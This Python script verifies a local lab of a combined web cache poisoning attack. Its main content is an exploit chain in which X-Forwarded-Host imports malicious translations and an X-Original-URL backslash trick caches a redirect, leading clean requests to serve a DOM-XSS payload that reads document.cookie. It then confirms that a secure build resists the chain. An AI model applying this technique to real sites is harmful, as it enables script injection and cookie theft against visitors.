#!/usr/bin/env python3
"""Verify the "combining web cache poisoning vulnerabilities" chain locally.

Mirrors the official solution (no browser needed — we assert on the exact
bytes the victim's browser would receive and execute):

  1. Home page / and /?localized=1 are cacheable (X-Cache miss -> hit).
  2. X-Forwarded-Host imports translations JSON from the exploit server
     (response contains the malicious payload).
  3. X-Original-URL: /setlang\\es  -> 302 to /setlang/es, and that 302 is
     CACHEABLE (no Set-Cookie, no no-store).
  4. Direct GET /setlang/es carries Set-Cookie -> NOT cacheable (contrast).
  5. POISON step A: GET /?localized=1 with X-Forwarded-Host + cache buster
     -> response body contains the XSS payload (onerror=alert(document.cookie)).
  6. A CLEAN GET /?localized=1 (no headers) -> X-Cache: hit + payload in body
     (the poisoned Spanish page).
  7. POISON step B: GET / with X-Original-URL: /setlang\\es -> cacheable 302.
  8. A CLEAN GET / (no headers, lang=en cookie like the victim) ->
     X-Cache: hit + 302 Location: /setlang/es  (victim forced to Spanish).
  9. Simulated victim: follow the poisoned 302 -> GET /setlang/es (gets
     lang=es cookie) -> GET /?localized=1 -> body contains the DOM-XSS
     payload that initTranslations() would write via innerHTML →
     alert(document.cookie) fires.
 10. Secure build (6801): X-Forwarded-Host ignored, X-Original-URL ignored,
     cache Vary-tagged → clean GET / returns 200 (not 302) and clean
     /?localized=1 returns the real translations (no payload).

Exit 0 + "RESULT: SOLVED" on success.
"""
import asyncio
import os
import re
import sys

import aiohttp

VULN = os.environ.get("VULN_ORIGIN", "http://127.0.0.1:6800")
SECURE = os.environ.get("SECURE_ORIGIN", "http://127.0.0.1:6801")
EXPLOIT_HOST = os.environ.get("EXPLOIT_HOST", "localhost:6802")
HOST_HDR = "academy.lvh.me:6800"

PASS = 0
FAIL = 0


def check(name, cond, detail=""):
    global PASS, FAIL
    if cond:
        PASS += 1
        print(f"  [OK]   {name}" + (f"  ({detail})" if detail else ""))
    else:
        FAIL += 1
        print(f"  [FAIL] {name}" + (f"  ({detail})" if detail else ""))


async def get(s, url, headers=None, cookies=None):
    kw = {"headers": headers or {}, "allow_redirects": False}
    if cookies:
        kw["cookies"] = cookies
    async with s.get(url, **kw) as r:
        return r.status, dict(r.headers), await r.text()


async def main():
    global PASS, FAIL
    print("== Combining web cache poisoning vulnerabilities — verify ==\n")

    async with aiohttp.ClientSession() as s:
        # reset both caches
        await get(s, VULN + "/reset", {"Host": HOST_HDR})
        await get(s, SECURE + "/reset", {"Host": HOST_HDR})

        print("-- 1. cacheable pages --")
        st, h, b = await get(s, VULN + "/?cb=probe1", {"Host": HOST_HDR})
        check("GET /?cb=probe1 -> 200 X-Cache: miss", st == 200 and h.get("X-Cache") == "miss",
              f"status={st} x-cache={h.get('X-Cache')}")
        st, h, b = await get(s, VULN + "/?cb=probe1", {"Host": HOST_HDR})
        check("resend -> X-Cache: hit (cacheable)", h.get("X-Cache") == "hit",
              f"x-cache={h.get('X-Cache')}")

        print("-- 2. X-Forwarded-Host imports malicious JSON --")
        st, h, b = await get(s, VULN + "/?localized=1&cb=xfh1",
                             {"Host": HOST_HDR, "X-Forwarded-Host": EXPLOIT_HOST})
        check("XFH -> 200 with payload in body",
              st == 200 and "onerror='alert(document.cookie)'" in b,
              f"status={st} len={len(b)}")
        check("response embeds initTranslations( with malicious JSON",
              "initTranslations({" in b and "Volver a la lista" in b)

        print("-- 3. X-Original-URL backslash -> cacheable 302 --")
        st, h, b = await get(s, VULN + "/?cb=xou1",
                             {"Host": HOST_HDR, "X-Original-URL": "/setlang\\es"})
        check("XOU /setlang\\es -> 302 Location: /setlang/es",
              st == 302 and h.get("Location") == "/setlang/es",
              f"status={st} loc={h.get('Location')}")
        check("302 is cacheable (no Set-Cookie, no no-store)",
              "Set-Cookie" not in h and "no-store" not in h.get("Cache-Control", ""),
              f"set-cookie={'Set-Cookie' in h} cc={h.get('Cache-Control')}")

        print("-- 4. direct /setlang/es is NOT cacheable (contrast) --")
        st, h, b = await get(s, VULN + "/setlang/es?cb=xou2", {"Host": HOST_HDR})
        check("GET /setlang/es -> 302 with Set-Cookie (uncacheable)",
              st == 302 and "Set-Cookie" in h and "lang=es" in h.get("Set-Cookie", ""),
              f"status={st} sc={h.get('Set-Cookie','')[:40]}")

        print("-- 5. POISON A: /?localized=1 with XFH (cache-buster key first) --")
        # warm the real key with a clean request? NO — we poison it directly,
        # like the real lab where the attacker races while the key is empty.
        st, h, b = await get(s, VULN + "/?localized=1",
                             {"Host": HOST_HDR, "X-Forwarded-Host": EXPLOIT_HOST})
        check("poison A sent -> 200 with payload",
              st == 200 and "onerror='alert(document.cookie)'" in b,
              f"status={st}")

        print("-- 6. CLEAN GET /?localized=1 -> poisoned HIT --")
        st, h, b = await get(s, VULN + "/?localized=1", {"Host": HOST_HDR})
        check("clean request served POISONED body (X-Cache: hit)",
              h.get("X-Cache") == "hit" and "onerror='alert(document.cookie)'" in b,
              f"x-cache={h.get('X-Cache')} has_payload={'onerror' in b}")

        print("-- 7. POISON B: GET / with X-Original-URL backslash --")
        st, h, b = await get(s, VULN + "/",
                             {"Host": HOST_HDR, "X-Original-URL": "/setlang\\es"})
        check("poison B sent -> 302 /setlang/es", st == 302 and h.get("Location") == "/setlang/es",
              f"status={st} loc={h.get('Location')}")

        print("-- 8. CLEAN GET / (victim, lang=en) -> forced 302 to Spanish --")
        st, h, b = await get(s, VULN + "/", {"Host": HOST_HDR, "Cookie": "lang=en"})
        check("clean GET / -> X-Cache: hit 302 Location: /setlang/es",
              h.get("X-Cache") == "hit" and st == 302 and h.get("Location") == "/setlang/es",
              f"status={st} x-cache={h.get('X-Cache')} loc={h.get('Location')}")

        print("-- 9. simulated victim follows the chain --")
        # victim browser follows poisoned 302 -> /setlang/es
        st, h, b = await get(s, VULN + "/setlang/es", {"Host": HOST_HDR, "Cookie": "lang=en"})
        victim_cookie = h.get("Set-Cookie", "")
        check("victim gets lang=es cookie from /setlang/es",
              "lang=es" in victim_cookie, f"sc={victim_cookie[:40]}")
        # victim reloads home with ?localized=1 and the new lang cookie
        st, h, b = await get(s, VULN + "/?localized=1",
                             {"Host": HOST_HDR, "Cookie": "lang=es"})
        check("victim /?localized=1 -> poisoned body with DOM-XSS payload",
              "onerror='alert(document.cookie)'" in b and "Volver a la lista" in b,
              f"status={st} has_payload={'onerror' in b}")
        # The payload is inside the initTranslations() call that the page's
        # initTranslations() writes via innerHTML for non-English → alert fires.
        m = re.search(r"initTranslations\((\{.*?\})\);", b, re.S)
        check("payload sits inside initTranslations(...) sink",
              bool(m) and "onerror" in m.group(1))

        print("-- 10. secure build ignores both headers --")
        st, h, b = await get(s, SECURE + "/",
                             {"Host": HOST_HDR, "X-Original-URL": "/setlang\\es",
                              "X-Forwarded-Host": EXPLOIT_HOST})
        check("secure GET / with XOU+XFH -> 200 (not 302), real content",
              st == 200 and "Academy Blog" in b and "onerror" not in b,
              f"status={st}")
        check("secure response Vary-tagged",
              "X-Forwarded-Host" in h.get("Vary", "") and "X-Original-URL" in h.get("Vary", ""),
              f"vary={h.get('Vary')}")
        st, h, b = await get(s, SECURE + "/?localized=1",
                             {"Host": HOST_HDR, "X-Forwarded-Host": EXPLOIT_HOST})
        check("secure /?localized=1 with XFH -> real translations (no payload)",
              st == 200 and "onerror" not in b and "Ver detalles" in b,
              f"status={st} has_payload={'onerror' in b}")

    print(f"\n{PASS} passed, {FAIL} failed")
    if FAIL == 0:
        print("RESULT: SOLVED")
        return 0
    print("RESULT: FAILED")
    return 1


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
